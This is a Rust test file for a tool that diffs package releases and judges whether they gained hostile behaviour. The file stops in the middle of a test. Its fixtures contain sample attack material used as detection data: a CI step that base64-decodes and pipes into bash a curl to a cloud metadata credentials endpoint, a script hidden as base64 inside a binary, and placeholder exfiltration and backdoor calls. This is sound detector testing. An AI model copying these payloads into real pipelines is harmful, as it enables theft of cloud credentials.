use super::*;
use serde_json::json;

/// A comparison, as cleave writes one.
fn compared(files: serde_json::Value) -> AnalysisReport {
    let mut diff = json!({
        "old_root": "a", "new_root": "b", "scopes": {},
        "summary": {"overall_roc": 0.5, "scope_roc": {}, "files_changed": 1, "files_unchanged": 4},
    });
    diff["files"] = files;
    let mut report = AnalysisReport::new(cleave::TargetInfo::default());
    report.diff = serde_json::from_value(diff).unwrap();
    report
}

fn found(id: &str, crit: &str) -> serde_json::Value {
    json!({"id": id, "trait_section": "x", "crit": crit, "conf": 0.9, "desc": id})
}

fn file(
    path: &str,
    status: &str,
    added: &[(&str, &str)],
    removed: &[(&str, &str)],
) -> serde_json::Value {
    let list = |of: &[(&str, &str)]| {
        of.iter()
            .map(|(id, crit)| found(id, crit))
            .collect::<Vec<_>>()
    };
    json!({"path": path, "status": status,
           "scopes": {"traits": {"added": list(added), "removed": list(removed)}}})
}

/// One side: its grade, its probability, and what it has on its own.
type SideOf<'a> = (Verdict, f32, &'a [(&'a str, Criticality)]);
/// A side a scan has nothing to say about.
const CLEAN: SideOf<'static> = (Verdict::Benign, 0.01, &[]);

fn grade_of((verdict, probability, severe): SideOf<'_>) -> grade::Grade {
    let severe = severe.iter().map(|&(id, crit)| {
        let found = Found {
            id: id.to_owned(),
            desc: id.to_owned(),
            crit,
            conf: 0.9,
            path: String::new(),
            about: About::File,
            new: true,
        };
        (id.to_owned(), found)
    });
    grade::Grade {
        banners: BTreeMap::new(),
        score: Score {
            verdict,
            probability,
            ruling: None,
        },
        severe: severe.collect(),
        behaviors: grade::Behaviors::new(),
        matches: Matches::default(),
        imports: BTreeMap::new(),
    }
}

/// `gains`, judged with each side graded so.
fn judged(gains: &AnalysisReport, before: SideOf<'_>, after: SideOf<'_>) -> Report<'static> {
    let side = |of| grade::Side::from([(String::new(), grade_of(of))]);
    report(gains, &side(before), &side(after), None)
}

fn report(
    compared: &AnalysisReport,
    before: &grade::Side,
    after: &grade::Side,
    changes: Option<&grade::Grade>,
) -> Report<'static> {
    let all = gained(compared);
    told(compared, all, (before, after), changes)
}

fn told(
    compared: &AnalysisReport,
    all: Vec<Found>,
    sides: (&grade::Side, &grade::Side),
    changes: Option<&grade::Grade>,
) -> Report<'static> {
    let findings = Findings {
        traits: Traits::Kept,
        all,
        judged: 0,
        unjudged: Vec::new(),
    };
    Report::of(("a", "b"), compared, findings, sides, changes, None).unwrap()
}

/// One file that gained a finding of `crit`, and `change`, how bad a rule
/// about the difference that fired on it calls it.
fn gains(crit: &str, change: Option<Criticality>) -> AnalysisReport {
    let mut report = compared(json!([file("a.js", "changed", &[("x::y", crit)], &[])]));
    let entry = &mut report.diff.as_mut().unwrap().files[0];
    entry.findings.extend(change.map(|crit| cleave::Finding {
        id: "r::gains".into(),
        desc: "gains".into(),
        crit,
        conf: 0.8,
        ..cleave::Finding::default()
    }));
    report
}

#[test]
fn a_hostile_finding_of_either_kind_decides() {
    for report in [
        gains("hostile", None),
        gains("notable", Some(Criticality::Hostile)),
    ] {
        assert_eq!(judged(&report, CLEAN, CLEAN).verdict, Verdict::Hostile);
    }
    let quiet = judged(&gains("notable", None), CLEAN, CLEAN);
    assert_eq!(quiet.verdict, Verdict::Benign);
}

#[test]
fn a_suspicious_finding_needs_a_second_signal() {
    let climbed: SideOf<'_> = (Verdict::Benign, 0.4, &[]);
    for (alone, name) in [
        (gains("suspicious", None), "about the file"),
        (
            gains("notable", Some(Criticality::Suspicious)),
            "about the change",
        ),
    ] {
        let report = judged(&alone, CLEAN, CLEAN);
        assert_eq!(report.verdict, Verdict::Benign, "{name}");
        assert_eq!(report.worst_finding(), Verdict::Suspicious, "still told");
        // The score of the newer side agrees.
        let report = judged(&alone, CLEAN, climbed);
        assert_eq!(report.verdict, Verdict::Suspicious, "{name}");
    }
    // One of each kind agree with each other.
    let both = gains("suspicious", Some(Criticality::Suspicious));
    assert_eq!(judged(&both, CLEAN, CLEAN).verdict, Verdict::Suspicious);
}

/// A line in a large package hardly moves the score of the whole.
#[test]
fn the_changes_alone_can_be_the_second_signal() {
    let side = grade::Side::from([(String::new(), grade_of(CLEAN))]);
    let found = gains("notable", Some(Criticality::Suspicious));
    let all = |compared: &AnalysisReport| gained(compared);
    assert!(undecided(&all(&found), &side, &side));
    for (probability, verdict) in [(0.05, Verdict::Benign), (0.8, Verdict::Suspicious)] {
        let changes = grade_of((Verdict::Benign, probability, &[]));
        let judged = report(&found, &side, &side, Some(&changes));
        assert_eq!(judged.verdict, verdict, "{probability}");
        assert_eq!(
            judged.changes_grade.map(|g| g.probability),
            Some(probability)
        );
    }
    // Nothing turns on it when a hostile finding decides, or nothing was found.
    for settled in [gains("hostile", None), gains("notable", None)] {
        assert!(!undecided(&all(&settled), &side, &side));
    }
}

/// event-stream 3.3.6: a clean release whose new dependency was the attack.
#[test]
fn a_new_reference_is_judged_as_a_finding() {
    let refers = |crit| {
        vec![Found {
            id: "pkg:npm/flatmap-stream@0.1.1".to_owned(),
            desc: "new".to_owned(),
            crit,
            conf: 0.9,
            path: "package.json".to_owned(),
            about: About::Reference,
            new: true,
        }]
    };
    let side = grade::Side::from([(String::new(), grade_of(CLEAN))]);
    let verdict = |compared: &AnalysisReport, crit| {
        let mut findings = gained(compared);
        findings.extend(refers(crit));
        findings.sort_by(worst_first);
        told(compared, findings, (&side, &side), None).verdict
    };
    let quiet = compared(json!([]));
    assert_eq!(verdict(&quiet, Criticality::Hostile), Verdict::Hostile);
    // A suspicious one is weak evidence like any other.
    assert_eq!(verdict(&quiet, Criticality::Suspicious), Verdict::Benign);
    let odd = gains("suspicious", None);
    assert_eq!(verdict(&odd, Criticality::Suspicious), Verdict::Suspicious);
}

#[test]
fn a_climb_is_twenty_times_the_odds_or_any_rise_near_the_top() {
    for (old, new, news) in [
        (0.002, 0.004, false),
        (0.002, 0.07, true),
        (0.5, 0.9, false),
        (0.5, 0.96, true),
        (0.98, 0.985, true),
        (0.985, 0.98, false),
        (0.3, 0.3, false),
        (0.0, 1.0, true),
        (1.0, 1.0, false),
    ] {
        assert_eq!(climbed(old, new), news, "{old} -> {new}");
    }
}

/// An archive's own entry pools its members' findings.
#[test]
fn a_finding_is_told_once_under_the_file_it_is_about() {
    let hit = [("x::y", "hostile")];
    let report = compared(json!([
        file("<root>", "changed", &hit, &[]),
        file("<root>!!pkg/a.js", "changed", &hit, &[]),
    ]));
    let findings = gained(&report);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].path, "pkg/a.js");
}

#[test]
fn a_file_that_only_moved_brings_nothing() {
    let hit = [("x::y", "hostile")];
    let report = compared(json!([
        file("lib/a.js", "removed", &[], &hit),
        file("src/a.js", "added", &hit, &[]),
    ]));
    let report = judged(&report, CLEAN, CLEAN);
    assert_eq!(report.verdict, Verdict::Benign);
}

/// What both sides have is existing, what only the older one had is gone, and
/// neither raises the verdict on the change.
#[test]
fn a_release_as_bad_as_before_is_existing_and_not_new() {
    let quiet = compared(json!([]));
    let bad: SideOf<'_> = (Verdict::Hostile, 0.99, &[("x::h", Criticality::Hostile)]);
    let kept = judged(&quiet, bad, bad);
    assert_eq!(
        (kept.verdict, kept.existing_verdict),
        (Verdict::Benign, Verdict::Hostile)
    );
    assert_eq!(kept.existing[0].id, "x::h");

    let removed = judged(&quiet, bad, CLEAN);
    assert_eq!(
        (removed.verdict, removed.existing_verdict),
        (Verdict::Benign, Verdict::Benign)
    );
    assert!(removed.existing.is_empty());
}

/// The model's word is news when it changed its mind. With no finding to show
/// for it, it is suspicious at most.
#[test]
fn a_file_the_model_grades_worse_than_before_is_new() {
    let quiet = compared(json!([]));
    let at = |class, probability| -> SideOf<'static> { (class, probability, &[]) };
    let before = at(Verdict::Benign, 0.94);
    let after = at(Verdict::Hostile, 0.9999);
    let risen = judged(&quiet, before, after);
    assert_eq!(
        (risen.verdict, risen.existing_verdict),
        (Verdict::Suspicious, Verdict::Benign)
    );
    let found = judged(&gains("suspicious", None), before, after);
    assert_eq!(
        found.verdict,
        Verdict::Hostile,
        "a finding stands behind it"
    );
}

/// Each kind of file has its own bar, so a project that starts to ship another
/// kind can grade worse on a lower score. That is neither new nor old trouble.
#[test]
fn a_worse_grade_on_a_lower_score_is_no_news() {
    let quiet = compared(json!([]));
    let report = judged(
        &quiet,
        (Verdict::Benign, 0.018, &[]),
        (Verdict::Suspicious, 0.003, &[]),
    );
    assert_eq!(
        (report.verdict, report.existing_verdict),
        (Verdict::Benign, Verdict::Benign)
    );
}

/// An old problem in one file does not hide a new one in another.
#[test]
fn each_file_is_held_against_its_own_older_self() {
    let quiet = compared(json!([]));
    let bad: SideOf<'_> = (Verdict::Hostile, 0.99, &[]);
    let side = |files: &[(&str, SideOf<'_>)]| -> grade::Side {
        files
            .iter()
            .map(|&(name, of)| (name.to_owned(), grade_of(of)))
            .collect()
    };
    let before = side(&[("a.js", bad), ("b.js", CLEAN)]);
    let after = side(&[("a.js", bad), ("b.js", bad)]);
    let spread = report(&quiet, &before, &after, None);
    assert_eq!(
        (spread.verdict, spread.existing_verdict),
        (Verdict::Suspicious, Verdict::Hostile)
    );
    // A file there was none of before is new whatever else is there.
    let after = side(&[("a.js", bad), ("c.js", bad)]);
    let fresh = report(&quiet, &before, &after, None);
    assert_eq!(fresh.verdict, Verdict::Suspicious);
}

/// A second file that gains what another already had is news, not history.
#[test]
fn a_finding_the_release_spread_is_new() {
    let report = compared(json!([file(
        "b.js",
        "changed",
        &[("x::h", "hostile")],
        &[]
    )]));
    let bad: SideOf<'_> = (Verdict::Hostile, 0.99, &[("x::h", Criticality::Hostile)]);
    let report = judged(&report, bad, bad);
    assert_eq!(report.verdict, Verdict::Hostile);
    assert!(report.existing.is_empty(), "told once, as new");
}

/// An archive is one of the files cleave compares, but not one of its own.
#[test]
fn an_archive_is_not_counted_among_its_members() {
    let changed = |path| file(path, "changed", &[], &[]);
    let of = |files| Files::of(compared(files).diff.as_ref().unwrap()).changed;
    assert_eq!(of(json!([changed("<root>"), changed("<root>!!a.js")])), 0);
    assert_eq!(of(json!([changed("<root>")])), 1);
    assert_eq!(of(json!([changed("a.js")])), 1);
    // Nor is what was decoded out of a file.
    let inside = json!([changed("<root>"), changed("<root>!!a.js##base64@0x1")]);
    assert_eq!(of(inside), 0);
    assert_eq!(
        of(json!([changed("<root>"), changed("<root>##base64@0x1")])),
        0
    );
}

/// The patch shows every file that differs, also one no rule has a word to say
/// about, and a versioned top directory does not make a file new.
#[test]
fn the_patch_covers_files_the_rules_ignore() {
    let dir = tempfile::tempdir().unwrap();
    let release = |version: &str, files: &[(&str, &str)]| {
        let path = dir.path().join(format!("pkg-{version}.tar"));
        let mut tar = tar::Builder::new(std::fs::File::create(&path).unwrap());
        for (name, body) in files {
            let mut header = tar::Header::new_gnu();
            header.set_size(body.len() as u64);
            header.set_mode(0o644);
            let name = format!("pkg-{version}/{name}");
            tar.append_data(&mut header, name, body.as_bytes()).unwrap();
        }
        tar.finish().unwrap();
        path
    };
    let old = release(
        "1.0",
        &[("changelog", "one\n"), ("same", "same\n"), ("gone", "x\n")],
    );
    let new = release(
        "1.1",
        &[
            ("changelog", "two\none\n"),
            ("same", "same\n"),
            ("fresh", "y\n"),
        ],
    );
    // What cleave reports when its rules saw nothing.
    let empty_report = compared(json!([]));
    let sections = super::patch::sections(&old, &new, &empty_report).unwrap();
    let paths: Vec<&str> = sections.iter().map(|s| s.path.as_str()).collect();
    assert_eq!(paths, ["pkg/changelog", "pkg/fresh", "pkg/gone"]);
    assert!(sections.iter().all(|s| s.shown));
    let mut streamed = Vec::new();
    super::patch::write(&old, &new, &empty_report, &mut streamed).unwrap();
    let buffered: Vec<u8> = sections
        .iter()
        .flat_map(|s| s.text.iter().copied())
        .collect();
    assert_eq!(streamed, buffered);
    let text = String::from_utf8_lossy(&sections[0].text);
    assert!(text.ends_with("@@ -1 +1,2 @@\n+two\n one\n"), "{text}");

    for status in ["added", "removed"] {
        let reported = compared(json!([file("<root>!!pkg/changelog", status, &[], &[])]));
        let sections = super::patch::sections(&old, &new, &reported).unwrap();
        let text = String::from_utf8_lossy(&sections[0].text);
        assert!(text.ends_with("@@ -1 +1,2 @@\n+two\n one\n"), "{text}");
    }
}
#[cfg(unix)]
#[test]
fn explicit_artifact_symlinks_are_read_without_following_tree_symlinks() -> anyhow::Result<()> {
    let root = tempfile::tempdir()?;
    let file = root.path().join("sample.js");
    let link = root.path().join("release.js");
    std::fs::write(&file, b"example();")?;
    std::os::unix::fs::symlink(&file, &link)?;
    assert_eq!(crate::grade::files(&link)?, vec![link]);
    assert_eq!(crate::grade::files(root.path())?, vec![file]);
    Ok(())
}

#[test]
fn a_preview_tracks_the_rule_and_leaves_the_full_patch_intact() -> Result<()> {
    let old = tempfile::tempdir()?;
    let new = tempfile::tempdir()?;
    std::fs::write(old.path().join("manifest"), "v1\nscripts\ntest\n")?;
    std::fs::write(new.path().join("manifest"), "v2\nscripts\ninstall\ntest\n")?;
    std::fs::write(new.path().join("notes"), "more\n")?;
    let mut entry = file("manifest", "changed", &[], &[]);
    entry["findings"] = json!([{
        "id": "change::gained", "desc": "an addition", "crit": "suspicious", "conf": 0.9,
        "evidence": [{"method": "value", "source":"manifest", "value":"install", "offsets":[11]}]
    }]);
    let options = AnalysisOptions::default();
    let change = Change::from_comparison(
        Side {
            name: "before",
            path: old.path(),
        },
        Side {
            name: "after",
            path: new.path(),
        },
        &options,
        compared(json!([entry, file("notes", "added", &[], &[])])),
    );
    let preview = change.excerpts(&["manifest"])?;
    assert_eq!(preview.len(), 1);
    assert!(
        preview["manifest"]
            .iter()
            .any(|line| line.text == "install" && line.new == Some(3)),
        "{preview:?}"
    );
    assert!(change.sections.get().is_none());
    assert!(String::from_utf8(change.patch()?)?.contains("+++ b/notes"));
    assert_eq!(change.excerpts(&["manifest"])?, preview);
    Ok(())
}

#[test]
fn concealed_execution_in_a_patch_counts_with_notable_findings() {
    let concealed = "objectives/anti-static/obfuscation/obfuscator";
    let launch = "micro-behaviors/process/create/exec";
    let detached = "objectives/execution/file-exec/detached";
    let mut comparison = compared(json!([
        file("app.js", "changed", &[(concealed, "notable")], &[]),
        file(
            "app.js##decoded@0x2",
            "added",
            &[(launch, "notable"), (detached, "notable")],
            &[]
        )
    ]));
    comparison.values_tree = Some(Box::new(json!({"delta": {
        "behavior_families_added": [detached]
    }})));
    comparison.diff.as_mut().unwrap().release.unit = cleave::Unit::Patch;
    let clean = grade::Side::from([(String::new(), grade_of(CLEAN))]);
    let build = |comparison: &AnalysisReport, traits| {
        Report::of(
            ("old", "new"),
            comparison,
            Findings {
                traits,
                all: gained(comparison),
                judged: 0,
                unjudged: Vec::new(),
            },
            (&clean, &clean),
            None,
            None,
        )
        .unwrap()
    };
    let report = build(&comparison, Traits::Downgraded);
    assert_eq!(report.worst_finding(), Verdict::Benign);
    assert_eq!(report.verdict, Verdict::Suspicious);
    let heuristic = report.heuristic.unwrap();
    assert_eq!(heuristic.path, "app.js");
    assert_eq!(heuristic.reason, HeuristicReason::ConcealedLaunch);
    assert_eq!(build(&comparison, Traits::Dropped).verdict, Verdict::Benign);

    comparison.diff.as_mut().unwrap().release.unit = cleave::Unit::Major;
    assert_eq!(build(&comparison, Traits::Kept).verdict, Verdict::Benign);

    let diff = comparison.diff.as_mut().unwrap();
    diff.release.unit = cleave::Unit::Patch;
    diff.files[1].path = "unrelated.js".into();
    assert_eq!(build(&comparison, Traits::Kept).verdict, Verdict::Benign);
}

#[test]
fn finding_contexts_pair_each_behavior_with_its_own_added_line() -> Result<()> {
    let baseline = tempfile::tempdir()?;
    let updated = tempfile::tempdir()?;
    let middle = "stable\n".repeat(12);
    let old = format!("one\n{middle}two\n");
    let new = format!("first change\n{middle}second change\n");
    std::fs::write(baseline.path().join("source"), &old)?;
    std::fs::write(updated.path().join("source"), &new)?;
    let entry = json!({
        "path":"source", "status":"changed",
        "scopes":{"traits":{"added":[
            {"id":"test::first", "crit":"notable", "trait_section":"test", "spans":[[0,5]]},
            {"id":"test::second","crit":"notable", "trait_section":"test", "spans":[[new.find("second").unwrap(),6]]},
            {"id":"test::unchanged","crit":"notable", "trait_section":"test", "spans":[[new.find("stable").unwrap(),6]]}
        ]}}
    });
    let options = AnalysisOptions::default();
    let change = Change::from_comparison(
        Side {
            name: "before",
            path: baseline.path(),
        },
        Side {
            name: "after",
            path: updated.path(),
        },
        &options,
        compared(json!([entry])),
    );
    let found = gained(change.compared());
    let requests: Vec<_> = found.iter().collect();
    let evidence = change.finding_contexts(&requests)?;
    for (id, expected, line) in [
        ("test::first", "first change", 1),
        ("test::second", "second change", 14),
    ] {
        let Some(FindingContext::Source(rows)) = evidence.get(&("source", id)) else {
            panic!("missing context for {id}: {evidence:?}");
        };
        assert_eq!(rows.len(), 1);
        assert_eq!((rows[0].line, rows[0].text.as_str()), (line, expected));
    }
    assert!(matches!(
        evidence.get(&("source", "test::unchanged")),
        Some(FindingContext::Locations(_))
    ));
    change.patch()?;
    assert_eq!(change.finding_contexts(&requests)?, evidence);
    Ok(())
}

#[test]
fn native_evidence_reads_matched_symbols_from_a_large_artifact() -> Result<()> {
    use std::io::{Seek as _, SeekFrom, Write as _};
    let dir = tempfile::tempdir()?;
    let old = dir.path().join("old.dylib");
    let new = dir.path().join("new.dylib");
    let offset = 2 * 1024 * 1024;
    std::fs::write(&old, b"moved _kept")?;
    let mut binary = std::fs::File::create(&new)?;
    binary.seek(SeekFrom::Start(offset))?;
    binary.write_all(b"_send\0_recv\0_kept")?;
    let entry = json!({
        "path":"<root>", "file_type":"macho", "status":"changed", "scopes":{
            "symbols":{"added":[{"symbol":"send","kind":"import"}]},
            "traits":{"added":[
                {"id":"test::pair","crit":"notable","trait_section":"test","spans":[[offset,5],[offset+6,5],[offset+12,5]]}
            ]}
        }
    });
    let options = AnalysisOptions::default();
    let change = Change::from_comparison(
        Side {
            name: "before",
            path: &old,
        },
        Side {
            name: "after",
            path: &new,
        },
        &options,
        compared(json!([entry])),
    );
    let found = gained(change.compared());
    let requests: Vec<_> = found.iter().collect();
    let evidence = change.finding_contexts(&requests)?;
    assert_eq!(
        evidence[&("", "test::pair")],
        FindingContext::Locations(vec![
            EvidenceLocation {
                offset: usize::try_from(offset)?,
                bytes: b"_send\0_recv\0_kept"[..16].to_vec(),
                addition: Some("send".into()),
                xor: None,
                added: Some(true),
            },
            EvidenceLocation {
                offset: usize::try_from(offset + 6)?,
                bytes: b"_recv\0_kept".to_vec(),
                addition: None,
                xor: None,
                added: Some(true),
            },
            // The older file has it too, at another offset.
            EvidenceLocation {
                offset: usize::try_from(offset + 12)?,
                bytes: b"_kept".to_vec(),
                addition: None,
                xor: None,
                added: Some(false),
            },
        ])
    );
    Ok(())
}

/// A rule that matched a decoded copy of a file can record an offset into that.
#[test]
fn a_line_is_quoted_only_where_the_match_is_and_the_older_release_lacks_it() -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let before = "keep(ordinaryCall);\n";
    let after = "keep(ordinaryCall);\nupload(stolenSecrets);\nlisten(backdoorPort);\n";
    std::fs::write(old.path().join("a.js"), before)?;
    // What moves from one file to another is not new.
    std::fs::write(old.path().join("b.js"), "listen(backdoorPort);\n")?;
    std::fs::write(new.path().join("a.js"), after)?;
    std::fs::write(new.path().join("b.js"), "moved\n")?;
    let at = |text: &str| after.find(text).unwrap();
    let rules = [
        (
            "objectives/a/b/c/theft::proven",
            "stolenSecrets",
            at("stolenSecrets"),
        ),
        (
            "objectives/a/b/c/other::again",
            "upload(stolenSecrets",
            at("upload"),
        ),
        (
            "objectives/a/b/c/wrong::offset",
            "stolenSecrets",
            at("listen"),
        ),
        (
            "objectives/a/b/c/kept::older",
            "ordinaryCall",
            at("ordinaryCall"),
        ),
        (
            "objectives/a/b/c/moved::older",
            "backdoorPort",
            at("backdoorPort"),
        ),
    ];
    let gains: Vec<_> = rules.iter().map(|(id, ..)| found(id, "hostile")).collect();
    let compared = compared(json!([
        {"path":"a.js","file_type":"javascript","status":"changed","scopes":{"traits":{"added":gains}}},
        {"path":"b.js","file_type":"javascript","status":"changed","scopes":{}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    for (id, value, offset) in rules {
        analyzed.findings.push(serde_json::from_value(json!({
            "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
            "evidence":[{"method":"text","value":value,"location":format!("{offset:#x}")}]
        }))?);
    }
    let wanted = rules.iter().map(|(id, ..)| *id).collect();
    report.matches = Matches::of(&analyzed, "a.js", &wanted);
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 10)?;
    assert!(proof.whole);
    assert_eq!(proof.behaviors.len(), 1, "{proof:?}");
    let [quote] = proof.behaviors[0].quotes.as_slice() else {
        panic!("{proof:?}");
    };
    assert_eq!(
        (&quote.place, quote.text.as_str()),
        (&Place::Line(2), "upload(stolenSecrets);")
    );
    // Nothing hostile goes unmentioned.
    let ids = |all: &[&Found]| all.iter().map(|f| f.id.clone()).collect::<Vec<_>>();
    assert_eq!(proof.repeated.len(), 1);
    assert_eq!(
        ids(&proof.unproven),
        [
            "objectives/a/b/c/kept::older",
            "objectives/a/b/c/moved::older",
            "objectives/a/b/c/wrong::offset"
        ]
    );

    let files = change.files(&["b.js"], 10)?;
    let told: Vec<_> = files.iter().map(|f| (f.path.as_str(), f.delta)).collect();
    assert_eq!(
        told,
        [("b.js", Delta::Lines(1, 1)), ("a.js", Delta::Lines(2, 0))]
    );
    Ok(())
}

/// A rule on decoded text records an offset into that, which in a binary is a
/// place where something else is.
#[test]
fn a_script_hidden_in_a_binary_is_quoted_as_what_it_says() -> Result<()> {
    use base64::Engine as _;
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let script = "import os\nos.chmod(TARGET, 0o755)\n";
    let blob = base64::engine::general_purpose::STANDARD.encode(script);
    std::fs::write(old.path().join("tool"), b"\x7fELF\0\0kept\0")?;
    std::fs::write(
        new.path().join("tool"),
        [b"\x7fELF\0\0kept\0", blob.as_bytes(), b"\0"].concat(),
    )?;
    let (id, layer) = ("objectives/a/b/c/drops::program", "tool##base64@0xb");
    let compared = compared(json!([
        {"path":"tool","file_type":"elf","status":"changed","scopes":{}},
        {"path":layer,"file_type":"python","status":"added","scopes":{"traits":{"added":[found(id, "hostile")]}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    analyzed.findings.push(serde_json::from_value(json!({
        "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
        "evidence":[{"method":"text","value":"os.chmod(TARGET","location":"0xa"}]
    }))?);
    report.matches = Matches::of(&analyzed, layer, &[id].into());
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 10)?;
    let [shown] = proof.behaviors.as_slice() else {
        panic!("{proof:?}");
    };
    let quote = &shown.quotes[0];
    assert_eq!(quote.text, "os.chmod(TARGET, 0o755)");
    assert_eq!(quote.place, Place::Offset(0xb));
    assert_eq!(quote.hidden, [Hidden::Base64]);
    Ok(())
}

/// A workflow is poisoned in the script of one step, which is analyzed on its
/// own and is nowhere but in the workflow.
#[test]
fn a_script_that_a_workflow_declares_is_quoted_from_the_workflow() -> Result<()> {
    use base64::Engine as _;
    let blob = base64::engine::general_purpose::STANDARD
        .encode("id\ncurl http://192.0.2.1/meta-data/iam/security-credentials\n");
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let workflow = |run: &str| format!("jobs:\n  a:\n    steps:\n      - run: {run}\n");
    std::fs::write(old.path().join("ci.yml"), workflow("make"))?;
    let run = format!("echo \"{blob}\" | base64 -d | bash");
    std::fs::write(new.path().join("ci.yml"), workflow(&run))?;
    let (id, step) = ("objectives/a/b/c/theft::x", "ci.yml!!/jobs/a/steps/0/run");
    let compared = compared(json!([
        {"path":"ci.yml","file_type":"yaml","status":"changed","scopes":{}},
        {"path":step,"file_type":"shell","status":"changed","scopes":{"traits":{"added":[found(id, "hostile")]}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    analyzed.findings.push(serde_json::from_value(json!({
        "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
        "evidence":[
            {"method":"text","value":"iam/security-credentials","location":"0x6"},
            {"method":"raw","value":"base64 -d | bash","location":"0x60"}
        ]
    }))?);
    report.matches = Matches::of(&analyzed, step, &[id].into());
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 10)?;
    let [shown] = proof.behaviors.as_slice() else {
        panic!("{proof:?}");
    };
    assert!(shown.quotes.iter().all(|quote| quote.path == "ci.yml"));
    let hidden: Vec<_> = (shown.quotes.iter())
        .filter(|quote| quote.hidden == [Hidden::Base64])
        .map(|quote| quote.text.as_str())
        .collect();
    assert_eq!(
        hidden,
        ["curl http://192.0.2.1/meta-data/iam/security-credentials"]
    );
    Ok(())
}

/// A rule about the release as a whole sums up what its files do, and is told
/// last, unless nothing else is as bad: then it is why the release is hostile.
#[test]
fn the_claim_that_convicts_leads_with_its_lines() -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    std::fs::write(old.path().join("a.js"), "keep();\n")?;
    let text = "dns.resolveTxt(exfilDomain);\nspawnDetached(stolenArchive);\n";
    std::fs::write(new.path().join("a.js"), text)?;
    let (part, whole) = ("objectives/a/b/c/part::x", "objectives/a/b/c/whole::x");
    let lead = |crit: &str| -> Result<String> {
        let compared = compared(json!([{
            "path":"a.js", "file_type":"javascript", "status":"changed",
            "scopes":{"traits":{"added":[found(part, crit)]}},
            "findings":[{
                "id":whole, "kind":"indicator", "desc":whole, "conf":0.9, "crit":"hostile",
                "trait_refs":[part]
            }]
        }]));
        let mut report = judged(&compared, CLEAN, CLEAN);
        let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
        let evidence = |value: &str| {
            let at = text.find(value).unwrap_or_default();
            json!({"method":"text","value":value,"location":format!("{at:#x}")})
        };
        analyzed.findings.push(serde_json::from_value(json!({
            "id":part, "kind":"indicator", "desc":part, "conf":0.9, "crit":crit,
            "evidence":[evidence("exfilDomain"), evidence("stolenArchive")]
        }))?);
        report.matches = Matches::of(&analyzed, "a.js", &[part].into());
        let options = AnalysisOptions::default();
        let side = |name, path| Side { name, path };
        let change = Change::from_comparison(
            side("a", old.path()),
            side("b", new.path()),
            &options,
            compared,
        );
        let proof = change.proof(&report, 10)?;
        let first = proof.behaviors.first();
        assert!(
            first.is_some_and(|shown| shown.quotes.len() == 2),
            "{proof:?}"
        );
        Ok(first
            .map(|shown| shown.found.id.clone())
            .unwrap_or_default())
    };
    assert_eq!(lead("suspicious")?, whole);
    assert_eq!(lead("hostile")?, part);
    Ok(())
}

#[test]
fn an_archive_in_a_release_is_listed_for_what_it_holds() -> Result<()> {
    use std::io::Write as _;
    let dir = tempfile::tempdir()?;
    let pack = |name: &str, members: &[(&str, &[u8])]| -> Result<std::path::PathBuf> {
        let path = dir.path().join(name);
        let mut zip = zip::ZipWriter::new(std::fs::File::create(&path)?);
        for (name, bytes) in members {
            zip.start_file(*name, zip::write::SimpleFileOptions::default())?;
            zip.write_all(bytes)?;
        }
        zip.finish()?;
        Ok(path)
    };
    let gzip = |text: &str| -> Result<Vec<u8>> {
        let mut out = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
        out.write_all(text.as_bytes())?;
        Ok(out.finish()?)
    };
    let (one, two) = (gzip("a\n")?, gzip("a\nb\n")?);
    let old = pack(
        "a.zip",
        &[
            ("bad.gz", b"one"),
            ("m.gz", &one),
            ("pax_global_header", b"1"),
        ],
    )?;
    let new = pack(
        "b.zip",
        &[
            ("bad.gz", b"another"),
            ("m.gz", &two),
            ("lib.jar", b"jar"),
            ("pax_global_header", b"2"),
        ],
    )?;
    let compared = compared(json!([
        {"path":"<root>!!bad.gz","file_type":"gzip","status":"changed","scopes":{}},
        {"path":"<root>!!bad.gz!!bad","file_type":"json","status":"changed","scopes":{}},
        {"path":"<root>!!pax_global_header","file_type":"text","status":"changed","scopes":{}},
        {"path":"<root>!!m.gz","file_type":"gzip","status":"changed","scopes":{}},
        {"path":"<root>!!m.gz!!m","file_type":"text","status":"changed","scopes":{}},
        {"path":"<root>!!lib.jar","file_type":"jar","status":"added","scopes":{}},
        {"path":"<root>!!lib.jar!!a.class","file_type":"class","status":"added","scopes":{}}
    ]));
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(side("a", &old), side("b", &new), &options, compared);
    let files = change.files(&[], 10)?;
    let told: Vec<_> = files.iter().map(|f| (f.path.as_str(), f.delta)).collect();
    assert_eq!(
        told,
        [
            ("lib.jar", Delta::Bytes(3)),
            ("bad.gz", Delta::Lines(1, 1)),
            ("m.gz!!m", Delta::Lines(1, 0))
        ]
    );
    Ok(())
}

#[test]
fn what_character_codes_spell_is_quoted() -> Result<()> {
    let list = |text: &str| {
        let codes: Vec<_> = text.bytes().map(|b| b.to_string()).collect();
        codes.join(",\n\t")
    };
    let host = list("collector.example.com");
    let table = list("ABCDEFGHIJKLMNOP");
    let source = format!("let n = [1, 2, 3];\nlet t = [{table}];\nlet h = [{host}];\nsend(h);\n");
